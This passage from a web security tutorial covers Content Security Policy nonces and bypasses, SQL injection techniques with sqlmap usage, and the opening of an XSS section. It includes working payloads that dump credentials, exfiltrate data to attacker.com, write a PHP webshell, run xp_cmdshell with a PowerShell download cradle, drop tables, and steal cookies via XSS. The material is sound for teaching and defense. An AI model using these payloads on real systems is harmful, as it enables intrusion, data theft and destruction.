<!-- Even with injection, this is BLOCKED: -->
<script>alert(document.cookie)</script>
<!-- ERROR: Refused to execute inline script because it violates CSP.
     Either the 'unsafe-inline' keyword, a hash, or a nonce is required. -->

<!-- Only scripts with the server-generated nonce execute: -->
<script nonce="r4nd0m123">
    // This is the legitimate app script
    loadUserData();
</script>
```

The nonce must be:
- Cryptographically random (at least 128 bits of entropy)
- Generated fresh for each page load
- Never reused
- Never predictable

---

### 4 CSP Bypass Techniques

Even strong CSPs can be bypassed if the whitelist includes certain types of resources. These techniques are critical for both understanding defensive gaps and for penetration testing.

#### Bypass 1: JSONP Endpoints on Whitelisted Domains

JSONP (JSON with Padding) endpoints accept a `callback` parameter and wrap their response in a function call. If a whitelisted domain has a JSONP endpoint, an attacker can use it to execute arbitrary JavaScript.

```
CSP Header: script-src 'self' https://api.trusted.com

Attacker finds: https://api.trusted.com/data?callback=FUNCTION_NAME
Response: FUNCTION_NAME({"key": "value"})

Exploit:
<script src="https://api.trusted.com/data?callback=alert(document.cookie)//"></script>

Browser executes: alert(document.cookie)//({"key": "value"})
-> callback parameter becomes executable JavaScript!
```

**Real-world example (Google JSONP bypass):**

```html
<!-- CSP: script-src 'self' https://accounts.google.com -->

<!-- accounts.google.com has legacy JSONP endpoints -->
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)">
</script>

<!-- Executes: alert(1)({"error": "invalid_token"}) -->
<!-- alert(1) is called as a function with the response as argument -->
```

#### Bypass 2: AngularJS ng-app Expression Injection

If AngularJS is loaded from a whitelisted CDN, attackers can use Angular template expressions to execute JavaScript without `<script>` tags.

```
CSP Header: script-src 'self' https://ajax.googleapis.com

Application uses AngularJS and reflects user input:
<div>Search results for: USER_INPUT</div>

Exploit payload (injected as USER_INPUT):
<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.2/angular.min.js">
</script>
<div ng-app>{{constructor.constructor('alert(document.cookie)')()}}</div>

How it works:
- AngularJS loaded from trusted CDN (passes CSP)
- ng-app bootstraps Angular on the div
- {{}} template expression evaluates JavaScript
- constructor.constructor accesses Function constructor
- Calls the function: alert(document.cookie)
```

This works because AngularJS template engine can execute arbitrary JS through the prototype chain.

#### Bypass 3: Open Redirects on Whitelisted Domain

If a whitelisted domain has an open redirect, it can be used as a proxy to load scripts from arbitrary locations.

```
CSP Header: script-src 'self' https://trusted.com

Scenario: trusted.com has open redirect at /redirect?url=TARGET

Exploit:
<script src="https://trusted.com/redirect?url=https://evil.com/xss.js">
</script>

Flow:
1. Browser requests trusted.com/redirect?url=evil.com/xss.js (passes CSP)
2. trusted.com returns 302 redirect to evil.com/xss.js
3. Browser follows redirect and loads evil.com/xss.js

Note: Modern browsers check CSP on the final URL after redirects.
Some browsers only checked the initial URL (now patched in most).
But this bypass still works in some configurations.
```

#### Bypass 4: Dangling Markup Injection (Steal CSRF Tokens)

When script execution is blocked, attackers can still steal data using HTML injection without JavaScript.

```
CSP Header: script-src 'none'; connect-src 'none'
(Strong CSP -- no scripts allowed)

Application reflects user input but does not escape HTML:
<input type="hidden" name="csrf_token" value="SECRET_TOKEN">
<p>Hello, USER_INPUT</p>

Exploit payload injected as USER_INPUT:
<img src="https://evil.com/collect?data=

The resulting HTML:
<input type="hidden" name="csrf_token" value="SECRET_TOKEN">
<p>Hello, <img src="https://evil.com/collect?data=</p>
...
<input name="secret" value="ANOTHER_SECRET">

How it works:
- The <img src attribute is opened but not closed
- Browser treats everything until the next quote as the src attribute
- src becomes: https://evil.com/collect?data=...CSRF_TOKEN...
- Browser makes GET request to attacker server WITH CSRF TOKEN in URL

Defense: img-src 'self' would block this exfiltration channel.
```

---

### CSP Report-Only Mode: 3-Phase Deployment

Deploying CSP without testing leads to broken applications. Report-Only mode lets you observe violations without enforcing them.

**Phase 1: Observe (Report-Only, permissive policy)**

```http
Content-Security-Policy-Report-Only: default-src 'self' 'unsafe-inline' 'unsafe-eval' https:; report-uri /csp-report
```

Goal: Capture all current resource loads. Run for 2-4 weeks across all pages. Collect reports to build whitelist.

**Phase 2: Tighten (Report-Only, target policy)**

```http
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self' 'nonce-{random}' https://cdn.trusted.com; style-src 'self' https://fonts.googleapis.com; img-src 'self' data: https:; font-src 'self' https://fonts.gstatic.com; connect-src 'self' https://api.example.com; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'; report-uri /csp-report
```

Goal: Test the intended final policy. Fix violations (add legitimate sources, add nonces to inline scripts). Run until violation reports drop to zero (minus any external scripts you cannot control).

**Phase 3: Enforce**

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-{random}' https://cdn.trusted.com; style-src 'self' https://fonts.googleapis.com; img-src 'self' data: https:; font-src 'self' https://fonts.gstatic.com; connect-src 'self' https://api.example.com; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'; report-uri /csp-report
```

Keep `report-uri` in enforcement mode to catch violations from edge cases and potential attacks.

---

### Nonce Generation

```python
# secure_csp.py -- Generating cryptographically secure CSP nonces

import secrets
import base64
from flask import Flask, g, request, make_response

app = Flask(__name__)

def generate_nonce() -> str:
    # Generate a cryptographically secure nonce for CSP.
    #
    # Requirements:
    # - Cryptographically random (not random.random() or time-based)
    # - At least 128 bits of entropy (16 bytes = 128 bits)
    # - Base64 encoded for use in HTTP headers
    # - New value generated per request (never reused)
    
    # secrets.token_bytes() uses os.urandom() -- cryptographically secure
    random_bytes = secrets.token_bytes(16)  # 128 bits
    
    # URL-safe base64 encoding (no padding issues)
    nonce = base64.urlsafe_b64encode(random_bytes).decode('utf-8')
    return nonce

@app.before_request
def set_nonce():
    # Generate a new nonce for every request.
    g.csp_nonce = generate_nonce()

@app.after_request
def set_csp_header(response):
    # Apply CSP header with current request nonce.
    nonce = g.get('csp_nonce', generate_nonce())
    
    csp_directives = [
        f"default-src 'self'",
        f"script-src 'self' 'nonce-{nonce}'",  # Only scripts with this nonce
        f"style-src 'self' 'unsafe-inline'",    # Inline styles still needed often
        f"img-src 'self' data: https:",
        f"font-src 'self' https://fonts.gstatic.com",
        f"connect-src 'self' https://api.example.com",
        f"object-src 'none'",                    # Block Flash, plugins
        f"base-uri 'self'",                      # Prevent base tag hijacking
        f"form-action 'self'",                   # Forms submit only to same origin
        f"frame-ancestors 'none'",               # Prevent clickjacking
        f"report-uri /csp-report",               # Report violations
    ]
    
    csp_value = '; '.join(csp_directives)
    response.headers['Content-Security-Policy'] = csp_value
    
    return response

@app.route('/page')
def render_page():
    nonce = g.csp_nonce  # Pass nonce to template
    return f'''
    <html>
    <head>
        <!-- Script with matching nonce -- will execute -->
        <script nonce="{nonce}">
            console.log("Legitimate script runs!");
        </script>
        
        <!-- Script WITHOUT nonce -- will be BLOCKED -->
        <script>
            // This will not run even if injected by XSS
            alert("I am blocked!");
        </script>
    </head>
    <body>
        <h1>CSP Nonce Demo</h1>
    </body>
    </html>
    '''

@app.route('/csp-report', methods=['POST'])
def csp_report():
    # Receive and log CSP violation reports.
    import json
    import logging
    
    report = request.get_json(force=True, silent=True)
    if report:
        violation = report.get('csp-report', {})
        logging.warning(f"CSP Violation: "
                       f"blocked-uri={violation.get('blocked-uri')} "
                       f"violated-directive={violation.get('violated-directive')} "
                       f"document-uri={violation.get('document-uri')}")
    
    return '', 204

if __name__ == '__main__':
    app.run()
```

**Hash-based CSP for static inline scripts:**

```python
import hashlib
import base64

def csp_hash_for_script(script_content: str) -> str:
    # Generate SHA-256 hash for a static inline script.
    # Use when the inline script content is fixed (not dynamic).
    
    # Hash the exact script content (including whitespace)
    content_bytes = script_content.encode('utf-8')
    hash_bytes = hashlib.sha256(content_bytes).digest()
    hash_b64 = base64.b64encode(hash_bytes).decode('utf-8')
    return f"'sha256-{hash_b64}'"

# Example usage:
script = "console.log('app initialized');"
csp_hash = csp_hash_for_script(script)
print(csp_hash)
# Output: 'sha256-abc123...' -- use this in CSP header

# In CSP header:
# script-src 'self' 'sha256-abc123...'
```

---

*[End of Part 1 -- Sections 5.1, 5.2, 5.3]*

*Part 2 covers: 5.4 Cross-Site Scripting (XSS), 5.5 Cross-Site Request Forgery (CSRF)*
*Part 3 covers: 5.6 SQL Injection, 5.7 Authentication and Session Management, 5.8 API Security, 5.9 WAF and Defense in Depth, Expert Discussion, Top 10 Checklist*


---

## 5.4 SQL Injection — The Complete Guide

### The Invisible Interpreter Problem

Imagine a login form. A developer writes code to check your credentials:

```sql
SELECT * FROM users WHERE username='INPUT' AND password='INPUT'
```

The developer sees this as a template — fill in the blanks with what the user typed. But the database sees something different: it sees SQL code. And if the user types SQL syntax instead of a simple username, the database obediently executes whatever it receives. This is SQL Injection — the boundary between "data" and "code" has dissolved.

```
Developer's mental model:
┌─────────────────────────────────────────────────────┐
│  Template: SELECT * FROM users                      │
│           WHERE username='[USER INPUT]'             │
│           AND password='[USER INPUT]'               │
│                                                     │
│  Input: alice / secretpassword123                   │
│                                                     │
│  Result: SELECT * FROM users                        │
│          WHERE username='alice'                     │
│          AND password='secretpassword123'           │
└─────────────────────────────────────────────────────┘

Reality when attacker inputs admin'-- :
┌─────────────────────────────────────────────────────┐
│  Input: admin'--  /  anything                       │
│                                                     │
│  Result: SELECT * FROM users                        │
│          WHERE username='admin'--' AND password='x' │
│                         ↑                           │
│                    Comment starts here              │
│                    Password check GONE              │
│                                                     │
│  Database sees: WHERE username='admin'              │
│  Logs in as admin with no password check!           │
└─────────────────────────────────────────────────────┘
```

The classic login bypass in full:

```sql
-- Normal query (what developer intended):
SELECT * FROM users WHERE username='alice' AND password='secret'

-- Injected query (attacker inputs: admin'--)
SELECT * FROM users WHERE username='admin'--' AND password='anything'

-- What executes (-- comments out everything after):
SELECT * FROM users WHERE username='admin'
-- Returns admin row → login succeeds → attacker is now admin
```

SQL Injection has been in the OWASP Top 10 every year since OWASP began tracking. It is responsible for some of the largest data breaches in history. Understanding it thoroughly is non-negotiable for any security professional.

---

### How SQL Injection Works — The Core Mechanics

#### Step 1: Identify the Injection Point

Any place user input reaches a SQL query is a potential injection point:

```
Common injection vectors:
┌──────────────────────────────────────────────────────────┐
│  GET parameters:  /search?q=INJECT                       │
│  POST body:       username=INJECT&password=INJECT        │
│  Cookies:         session=INJECT                         │
│  HTTP headers:    User-Agent: INJECT                     │
│                   X-Forwarded-For: INJECT                │
│                   Referer: INJECT                        │
│  Path segments:   /user/INJECT/profile                   │
│  JSON body:       {"id": "INJECT"}                       │
│  XML body:        <id>INJECT</id>                        │
└──────────────────────────────────────────────────────────┘
```

#### Step 2: Determine if Injection is Possible

Test with characters that break SQL syntax:

```
Test inputs and what they reveal:
'         → Single quote — may cause syntax error
''        → Two quotes — should restore normal behavior
`         → Backtick — MySQL identifier quoting
"         → Double quote — alternate string delimiter
;         → Statement terminator
-- -      → Comment (MySQL/MSSQL)
#         → Comment (MySQL)
/**/      → Block comment
AND 1=1   → Always true — should behave like no injection
AND 1=2   → Always false — should change response
```

#### Step 3: Classify the Injection Type

```
SQLi Classification Tree:
                    ┌─────────────────┐
                    │  SQL Injection   │
                    └────────┬────────┘
                             │
              ┌──────────────┼──────────────┐
              ▼              ▼              ▼
        ┌──────────┐  ┌──────────┐  ┌──────────┐
        │ In-Band  │  │  Blind   │  │Out-of-Band│
        └────┬─────┘  └────┬─────┘  └──────────┘
             │             │
       ┌─────┴─────┐  ┌────┴────┐
       ▼           ▼  ▼         ▼
  ┌─────────┐ ┌──────┐ ┌──────┐ ┌──────────┐
  │  Error  │ │Union │ │Bool  │ │  Time    │
  │  Based  │ │Based │ │Based │ │  Based   │
  └─────────┘ └──────┘ └──────┘ └──────────┘
```

---

### Type 1: In-Band Error-Based SQLi

The database error message is returned to the user. Extract data by forcing errors that contain query results.

**MySQL Error-Based:**

```sql
-- Extract current database user:
' AND extractvalue(1, concat(0x7e, (SELECT user()))) --

-- Error returned: XPATH syntax error: '~root@localhost'
--                                        data extracted!

-- Extract database version:
' AND extractvalue(1, concat(0x7e, (SELECT version()))) --
-- Error: XPATH syntax error: '~8.0.32-MySQL Community Server'

-- Extract all databases:
' AND extractvalue(1, concat(0x7e, (SELECT group_concat(schema_name)
  FROM information_schema.schemata))) --

-- Extract tables from a database:
' AND extractvalue(1, concat(0x7e, (SELECT group_concat(table_name)
  FROM information_schema.tables
  WHERE table_schema='targetdb'))) --

-- Extract columns from a table:
' AND extractvalue(1, concat(0x7e, (SELECT group_concat(column_name)
  FROM information_schema.columns
  WHERE table_name='users'))) --

-- Extract actual data:
' AND extractvalue(1, concat(0x7e, (SELECT concat(username,':',password)
  FROM users LIMIT 0,1))) --
```

**Alternative MySQL error function:**

```sql
-- updatexml() also works:
' AND updatexml(1, concat(0x7e, (SELECT user())), 1) --
-- Error: XPATH syntax error: '~root@localhost'
```

**MSSQL Error-Based:**

```sql
-- Type conversion trick — force string into int:
' AND 1=convert(int, (SELECT @@version)) --
-- Error: Conversion failed when converting the nvarchar value
--        'Microsoft SQL Server 2019...' to data type int.

-- Or using cast():
' AND 1=cast((SELECT TOP 1 username FROM users) AS int) --

-- Extract all table names:
' AND 1=convert(int, (SELECT TOP 1 table_name
  FROM information_schema.tables)) --
```

**When to use:** Application displays database error messages. Common in development environments, misconfigured production servers, or legacy applications.

```
Error-Based SQLi Flow:
┌──────────┐    inject     ┌────────────┐
│ Attacker │ ────────────► │ Web App    │
│          │               └─────┬──────┘
│          │                     │ malformed SQL
│          │               ┌─────▼──────┐
│          │               │  Database  │
│          │               └─────┬──────┘
│          │    error msg        │ syntax error +
│          │ ◄───────────────────┘ data in message
└──────────┘
```

---

### Type 2: In-Band Union-Based SQLi

The UNION operator combines results of two SELECT statements. By injecting a UNION SELECT, we append our own query results to the legitimate output.

**Step 1: Determine number of columns**

```sql
-- Keep adding columns until error:
' ORDER BY 1 --     → no error
' ORDER BY 2 --     → no error
' ORDER BY 3 --     → no error
' ORDER BY 4 --     → ERROR: "Unknown column '4' in 'order clause'"
-- So the original query has 3 columns

-- Alternative: UNION NULL method
' UNION SELECT NULL --             → error (wrong column count)
' UNION SELECT NULL,NULL --        → error
' UNION SELECT NULL,NULL,NULL --   → no error → 3 columns confirmed
```

**Step 2: Find displayable columns**

```sql
-- Replace NULLs with test strings one at a time:
' UNION SELECT 'test1',NULL,NULL --
' UNION SELECT NULL,'test2',NULL --
' UNION SELECT NULL,NULL,'test3' --

-- Whichever 'testN' string appears in page output = displayable column
```

**Step 3: Extract data**

```sql
-- Get database version (MySQL):
' UNION SELECT NULL,version(),NULL --

-- Get current database name:
' UNION SELECT NULL,database(),NULL --

-- Get current user:
' UNION SELECT NULL,user(),NULL --

-- List all databases:
' UNION SELECT NULL,group_concat(schema_name),NULL
  FROM information_schema.schemata --

-- List tables in target database:
' UNION SELECT NULL,group_concat(table_name),NULL
  FROM information_schema.tables
  WHERE table_schema=database() --

-- List columns in users table:
' UNION SELECT NULL,group_concat(column_name),NULL
  FROM information_schema.columns
  WHERE table_name='users' --

-- Dump usernames and passwords:
' UNION SELECT NULL,concat(username,':',password),NULL
  FROM users --

-- Dump multiple rows:
' UNION SELECT NULL,group_concat(username,':',password SEPARATOR '\n'),NULL
  FROM users --
```

**Database fingerprinting via UNION:**

```sql
-- Which database? Try each:
' UNION SELECT NULL,@@version,NULL --              -- MySQL / MSSQL
' UNION SELECT NULL,version(),NULL --              -- MySQL / PostgreSQL
' UNION SELECT NULL,banner,NULL FROM v$version --  -- Oracle
' UNION SELECT NULL,sqlite_version(),NULL --       -- SQLite
```

```
Union-Based SQLi Flow:
Original query: SELECT name, price FROM products WHERE id='INPUT'

Injected:       SELECT name, price FROM products WHERE id=''
                UNION SELECT username, password FROM users --'

┌─────────────────────────────────────────┐
│ Response shows:                         │
│  Product list:      ← legitimate        │
│  ──────────────                         │
│  admin : 5f4dcc3b5  ← injected!        │
│  alice : d8578edf   ← credentials      │
│  bob   : 827ccb0e   ← dumped           │
└─────────────────────────────────────────┘
```

---

### Type 3: Blind Boolean-Based SQLi

No data appears in the response, but the page behaves differently based on whether the SQL condition is TRUE or FALSE.

**Basic boolean detection:**

```sql
-- Page shows normally (TRUE condition):
' AND 1=1 --

-- Page shows error or different content (FALSE condition):
' AND 1=2 --

-- Confirmed: boolean-based SQLi is possible
```

**Extracting data character by character:**

```sql
-- Is the first character of the username 'a'?
' AND SUBSTRING((SELECT username FROM users WHERE id=1),1,1)='a' --

-- Binary search (much faster — finds char in ~7 queries):
' AND ASCII(SUBSTRING((SELECT username FROM users WHERE id=1),1,1))>109 --

-- Get length of username first:
' AND LENGTH((SELECT username FROM users WHERE id=1))=5 --
```

```
Boolean-Based SQLi Speed Reality:
┌────────────────────────────────────────────────────────┐
│  Target: Extract password hash (32 hex chars)          │
│  Characters in set: 16 (0-9, a-f)                     │
│  Queries per char with binary search: ~4               │
│  Total queries: 32 × 4 = 128 requests                  │
│  At 10 requests/second: ~13 seconds                    │
│                                                        │
│  With sqlmap: fully automated. Still extracts          │
│  the full database — just slower than union-based.     │
└────────────────────────────────────────────────────────┘
```

---

### Type 4: Blind Time-Based SQLi

No visible difference in response at all. But you can make the database pause and measure whether the response is slow. If the response takes longer, the condition was TRUE.

**MySQL:**

```sql
-- Cause 5-second delay unconditionally:
' AND SLEEP(5) --

-- Conditional delay:
' AND IF(SUBSTRING((SELECT user()),1,1)='r', SLEEP(5), 0) --
-- 5 second delay = TRUE (first char is 'r')
-- Instant response = FALSE
```

**PostgreSQL:**

```sql
-- Basic delay:
'; SELECT pg_sleep(5) --

-- Conditional:
'; SELECT CASE WHEN (username='admin') THEN pg_sleep(5)
  ELSE pg_sleep(0) END FROM users --
```

**MSSQL:**

```sql
-- Basic delay:
'; WAITFOR DELAY '0:0:5' --

-- Conditional:
'; IF (SELECT COUNT(*) FROM users WHERE username='admin')>0
   WAITFOR DELAY '0:0:5' --
```

**Oracle:**

```sql
-- dbms_pipe approach:
' AND 1=dbms_pipe.receive_message('x',5) --
```

```
Time-Based SQLi Flow:
┌──────────────────────────────────────────────────────────┐
│  Request 1: ' AND IF(ASCII(SUBSTR(db,1,1))>100,          │
│                       SLEEP(5),0)--                      │
│  Response time: 5.2 seconds  → condition TRUE            │
│                                                          │
│  Request 2: ' AND IF(ASCII(SUBSTR(db,1,1))>113,          │
│                       SLEEP(5),0)--                      │
│  Response time: 0.1 seconds  → condition FALSE           │
│                                                          │
│  Binary search converges on exact character value        │
│  Repeat for every character of every field               │
└──────────────────────────────────────────────────────────┘
```

---

### Type 5: Out-of-Band SQLi

Force the database to make an outbound connection to an attacker-controlled server carrying exfiltrated data.

**MySQL DNS exfiltration:**

```sql
-- Trigger DNS lookup carrying data (requires FILE privilege):
' UNION SELECT LOAD_FILE(concat('\\\\', (SELECT password FROM users LIMIT 1),
  '.attacker.com\\share')) --
-- Database server makes DNS lookup for: {password}.attacker.com
```

**MSSQL via xp_cmdshell:**

```sql
-- Execute OS commands with data exfiltration:
'; EXEC xp_cmdshell 'nslookup data.attacker.com' --
'; EXEC xp_cmdshell 'curl http://attacker.com/?data=secret' --
```

**Detection tools:**

```
Out-of-Band Listener Options:
┌─────────────────────────────────────────────┐
│  Burp Collaborator  → built into Burp Suite │
│  interactsh         → open source           │
│  canarytokens.org   → simple DNS canary     │
│                                             │
│  sqlmap: --dns-domain attacker.com          │
└─────────────────────────────────────────────┘
```

---

### SQLi Syntax Reference by Database

```
┌──────────────────┬──────────────────┬──────────────────┬──────────────────┬──────────────┐
│  Feature         │  MySQL           │  PostgreSQL      │  MSSQL           │  Oracle      │
├──────────────────┼──────────────────┼──────────────────┼──────────────────┼──────────────┤
│  Comment (line)  │  -- or #         │  --              │  --              │  --          │
│  Comment (block) │  /* ... */       │  /* ... */       │  /* ... */       │  /* ... */   │
│  String concat   │  CONCAT(a,b)     │  a || b          │  a + b           │  a || b      │
│  Version query   │  @@version       │  version()       │  @@version       │  v$version   │
│  Current user    │  user()          │  current_user    │  system_user     │  user        │
│  Current DB      │  database()      │  current_database│  db_name()       │  global_name │
│  Sleep function  │  SLEEP(n)        │  pg_sleep(n)     │  WAITFOR DELAY   │  dbms_pipe   │
│  Substring       │  SUBSTRING(s,p,l)│  SUBSTRING(s,p,l)│  SUBSTRING(s,p,l)│  SUBSTR(s,p,l│
│  Limit rows      │  LIMIT n         │  LIMIT n         │  TOP n           │  ROWNUM<=n   │
│  Error-based     │  extractvalue()  │  CAST errors     │  convert(int,..) │  UTL_HTTP    │
│  File read       │  LOAD_FILE()     │  COPY FROM       │  BULK INSERT     │  UTL_FILE    │
│  File write      │  INTO OUTFILE    │  COPY TO         │  BCP             │  UTL_FILE    │
│  Cmd execution   │  sys_exec (UDF)  │  COPY FROM prog  │  xp_cmdshell     │  Java stored │
│  Schema tables   │  information_schema│information_schema│information_schema│ all_tables  │
│  Stacked queries │  Yes (PDO only)  │  Yes             │  Yes             │  No          │
└──────────────────┴──────────────────┴──────────────────┴──────────────────┴──────────────┘
```

---

### Advanced SQLi Techniques

#### Second-Order SQLi

Input appears safe when stored, but is used unsafely later.

```
Second-Order SQLi Flow:
┌─────────────────────────────────────────────────────────┐
│  Step 1 — Registration (input stored safely):           │
│  Username: admin'--                                     │
│  Query: INSERT INTO users VALUES(?, ?, ?)  ← safe!     │
│  Stored in DB: username = "admin'--"                    │
│                                                         │
│  Step 2 — Password change (stored value used unsafely): │
│  Code: "UPDATE users SET pwd='" + newpwd +              │
│        "' WHERE username='" + SESSION_USERNAME + "'"    │
│                                                         │
│  Session username pulled from DB = admin'--             │
│                                                         │
│  Resulting query:                                       │
│  UPDATE users SET pwd='newpwd' WHERE username='admin'-- │
│                                                         │
│  Comment truncates! Updates admin's password!           │
└─────────────────────────────────────────────────────────┘
```

#### SQLi via HTTP Headers

```python
# Vulnerable logging code:
cursor.execute("INSERT INTO logs (ip, agent, page) VALUES ('" +
               request.headers['X-Forwarded-For'] + "', '" +
               request.headers['User-Agent'] + "', '" +
               request.path + "')")

# Injection via X-Forwarded-For:
# X-Forwarded-For: 1.1.1.1', (SELECT password FROM users LIMIT 1), '1

# Or User-Agent:
# User-Agent: Mozilla', (SELECT version()), '
```

#### JSON-Based SQLi

```json
// Normal request:
{"user_id": 1}

// Injected:
{"user_id": "1 UNION SELECT username,password,null FROM users--"}
```

```python
# Vulnerable code:
user_id = request.json['user_id']  # Could be a string!
query = f"SELECT * FROM data WHERE user_id = {user_id}"  # Injection!
```

#### Stacked Queries

```sql
-- MSSQL (supports stacked queries):
'; DROP TABLE users --
'; INSERT INTO users VALUES('hacker','hacker','admin') --
'; EXEC xp_cmdshell 'net user hacker P@ssw0rd /add' --

-- PostgreSQL (supports stacked queries):
'; CREATE TABLE shell_output (output text) --
'; COPY shell_output FROM PROGRAM 'id' --
'; SELECT * FROM shell_output --
```

---

### Privilege Escalation via SQLi

#### MySQL: File Read and Write

```sql
-- Read server files (requires FILE privilege):
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL,NULL --
' UNION SELECT LOAD_FILE('/var/www/html/config.php'),NULL,NULL --

-- Write webshell to web root:
' UNION SELECT '<?php system($_GET["cmd"]); ?>'
  INTO OUTFILE '/var/www/html/cmd.php' --

-- Access: http://victim.com/cmd.php?cmd=whoami
-- Returns: www-data
```

```
MySQL File Write Attack Chain:
SQLi → FILE Privilege → INTO OUTFILE → Webshell → RCE
```

#### MSSQL: xp_cmdshell

```sql
-- Check if xp_cmdshell is enabled:
'; SELECT name,is_disabled FROM sys.configurations
   WHERE name='xp_cmdshell' --

-- Enable it (requires sysadmin):
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE --
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE --

-- Execute OS commands:
'; EXEC xp_cmdshell 'whoami' --
'; EXEC xp_cmdshell 'net user' --
'; EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(http://attacker.com/rev.ps1)"' --
```

---

### Automated Exploitation with sqlmap

```bash
# Basic scan:
sqlmap -u "http://target.com/page?id=1"

# Specify injection parameter:
sqlmap -u "http://target.com/page?id=1&cat=2" -p id

# POST request:
sqlmap -u "http://target.com/login" --data="user=admin&pass=test"

# With session cookie:
sqlmap -u "http://target.com/page?id=1" --cookie="PHPSESSID=abc123"

# List all databases:
sqlmap -u "http://target.com/page?id=1" --dbs

# List tables in a database:
sqlmap -u "http://target.com/page?id=1" -D targetdb --tables

# Dump a specific table:
sqlmap -u "http://target.com/page?id=1" -D targetdb -T users --dump

# Dump specific columns:
sqlmap -u "http://target.com/page?id=1" -D targetdb -T users -C username,password --dump

# More aggressive scan:
sqlmap -u "http://target.com/page?id=1" --level=5 --risk=3

# Test HTTP headers:
sqlmap -u "http://target.com/page" --headers="X-Forwarded-For: *"

# Attempt OS shell:
sqlmap -u "http://target.com/page?id=1" --os-shell

# File read:
sqlmap -u "http://target.com/page?id=1" --file-read="/etc/passwd"

# Bypass WAF with tamper scripts:
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment,charencode

# Common tamper scripts:
# space2comment   → replaces spaces with /**/
# charencode      → URL-encodes payload characters
# randomcase      → mixes upper and lower case
# between         → replaces > with BETWEEN operator
# equaltolike     → replaces = with LIKE
# base64encode    → base64-encodes the payload
```

---

### SQL Injection Defense

#### 1. Parameterized Queries

```python
# Python — VULNERABLE:
cursor.execute("SELECT * FROM users WHERE username='" + username + "'")

# Python — SAFE:
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))

# Python sqlite3:
conn.execute("SELECT * FROM users WHERE id = ?", (user_id,))
```

```java
// Java — VULNERABLE:
Statement stmt = conn.createStatement();
stmt.executeQuery("SELECT * FROM users WHERE username='" + username + "'");

// Java — SAFE (PreparedStatement):
PreparedStatement stmt = conn.prepareStatement(
    "SELECT * FROM users WHERE username = ?");
stmt.setString(1, username);
ResultSet rs = stmt.executeQuery();
```

```php
// PHP — VULNERABLE:
$result = mysqli_query($conn, "SELECT * FROM users WHERE user='" . $_GET['u'] . "'");

// PHP — SAFE (PDO):
$stmt = $pdo->prepare("SELECT * FROM users WHERE user = ?");
$stmt->execute([$_GET['u']]);
```

#### 2. ORM Frameworks

```python
# SQLAlchemy — SAFE:
users = db.session.query(User).filter(User.username == username).all()

# SQLAlchemy — DANGEROUS (avoid raw SQL):
users = db.session.execute(f"SELECT * FROM users WHERE username='{username}'")
```

#### 3. Stored Procedures — With Caution

```sql
-- Safe: parameters used as data, not SQL:
CREATE PROCEDURE GetUser @username NVARCHAR(50)
AS
    SELECT * FROM users WHERE username = @username
GO

-- Still VULNERABLE if procedure uses dynamic SQL internally:
-- EXEC('SELECT * FROM users WHERE username = ''' + @username + '''')
-- Dynamic SQL inside SP = still injectable
```

#### 4. Least Privilege Database Accounts

```sql
-- Create restricted app user:
CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'strongpassword';

-- Grant only what is needed:
GRANT SELECT, INSERT, UPDATE ON appdb.products TO 'app_user'@'localhost';
GRANT SELECT ON appdb.users TO 'app_user'@'localhost';

-- Never grant: FILE, SUPER, DROP, CREATE, or xp_cmdshell access
```

**Defense Summary:**

```
SQLi Defense Priority:
┌──────────────────────────────────────────────────────────┐
│  Priority 1 (MUST):                                      │
│  ├── Parameterized queries / prepared statements        │
│  └── ORMs with safe query construction                  │
│                                                          │
│  Priority 2 (SHOULD):                                    │
│  ├── Least-privilege DB accounts                        │
│  ├── Input validation / allowlisting                    │
│  └── Never show DB errors to users                      │
│                                                          │
│  Priority 3 (GOOD to have):                             │
│  ├── WAF with SQLi rules                                │
│  ├── Database activity monitoring                       │
│  └── SQLi scanning in CI/CD pipeline                   │
└──────────────────────────────────────────────────────────┘
```

---

## 5.5 Cross-Site Scripting (XSS) — Complete Guide

### The Wrong Interpreter Problem

Imagine a comment box on a blog. You type a comment, it gets saved to the database, and when others visit the page, your comment appears. Simple.

Now imagine you type: `<script>alert(document.cookie)</script>`

If the developer takes your text and drops it directly into the HTML, the browser does not see a comment — it sees a script tag. It executes the JavaScript. Every user who loads that page now runs your code in their browser, with full access to their session cookies, their DOM, their keystrokes.

This is Cross-Site Scripting (XSS). Unlike SQL injection where you attack the server's interpreter, XSS attacks the browser's interpreter — you make a victim's browser execute your JavaScript as if it came from the trusted website.

```
Normal page rendering:
┌──────────────┐     HTML      ┌──────────────┐    renders    ┌──────────┐
│   Server     │ ────────────► │   Browser    │ ───────────► │  Page    │
└──────────────┘               └──────────────┘               └──────────┘

XSS — injected script executes in victim's browser:
┌──────────────┐  HTML with    ┌──────────────┐   executes!   ┌──────────┐
│   Server     │  <script>evil │   Browser    │ ────────────► │Attacker's│
│  (stores     │ ────────────► │  (victim's)  │               │  Code    │
│  attacker's  │               └──────────────┘               └──────────┘
│   payload)   │                      │
└──────────────┘                      ▼ steals cookies, captures keystrokes
                              ┌──────────────┐
                              │  Attacker's  │
                              │   server     │
                              └──────────────┘
```

XSS is the most prevalent web vulnerability in existence. OWASP's data consistently shows it in the top three. Understanding all three types is essential.

---

### Type 1: Reflected XSS

The payload is in the HTTP request and immediately reflected in the response. It is not stored anywhere.

```
Reflected XSS Flow:
┌──────────────────────────────────────────────────────────┐
│  1. Vulnerable URL: /search?q=<script>alert(1)</script>  │
│                                                          │
│  2. Server response:                                     │
│     <html>                                               │
│       <p>Results for: <script>alert(1)</script></p>      │
│     </html>                                              │
│                                                          │
│  3. Browser executes the script                          │
│                                                          │
│  4. Attacker sends victim a link to that URL             │
│     Victim clicks → victim's browser runs attacker code  │
└──────────────────────────────────────────────────────────┘
```

**Delivery via phishing:**

```
Attacker crafts URL:
https://trusted-bank.com/search?q=<script>
  document.location='https://attacker.com/steal?c='+document.cookie
</script>

URL-encoded form sent in phishing email:
https://trusted-bank.com/search?q=%3Cscript%3Edocument.location%3D...

